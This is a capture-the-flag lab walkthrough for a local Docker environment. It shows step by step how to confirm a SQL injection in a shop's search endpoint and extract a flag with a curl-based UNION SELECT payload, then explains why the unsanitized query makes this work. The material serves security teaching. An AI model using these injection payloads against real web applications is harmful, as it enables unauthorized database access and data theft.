# WALKTHROUGH: every command is run from inside the attacker SSH shell

> Replace each "Output" block with YOUR real terminal output after testing.

## Step 0: Start the lab (on the host)

```bash
cp .env.example .env && docker compose up -d --build
docker compose ps
```

## Step 1: Connect via SSH

```bash
ssh -p 2222 c213_operator@127.0.0.1
```

You are now inside the `attacker` container.

## Step 2: Prove network isolation

The database is on `internal-net` only, so it must be unreachable:

```bash
ping -c 1 db
```
Expected: `ping: bad address 'db'` (DNS fails, there is no route).

The proxy is reachable through Docker DNS:

```bash
curl -i http://proxy
```
Expected: `HTTP/1.1 200 OK` and the "Code213 Shop" page.

## Step 3: Explore the application

```bash
curl "http://proxy/search?q=baguette"
```
Expected: a list with the product `Baguette`.

## Step 4: Confirm the injection

```bash
curl -G "http://proxy/search" --data-urlencode "q='"
```
Expected: a `SQL error` message, so the input reaches the database unsanitized.

## Step 5: Extract the flag with UNION

The query returns 3 columns (`id`, `name`, `description`), so our UNION needs 3 columns too:

```bash
curl -G "http://proxy/search" \
  --data-urlencode "q=' UNION SELECT id,flag,'x' FROM secrets--"
```

Expected output contains:

```
CODE213{bakery_flag_sqli_2026}
```

## Why it works

1. `curl` sends the payload to `proxy` (the single entry point on both networks).
2. `proxy` forwards it over `internal-net` to `web-app`.
3. `web-app` concatenates the payload into the SQL, so `db` executes `... UNION SELECT id,flag,'x' FROM secrets`.
4. The flag row comes back through `web-app` and `proxy` to the player's SSH terminal.
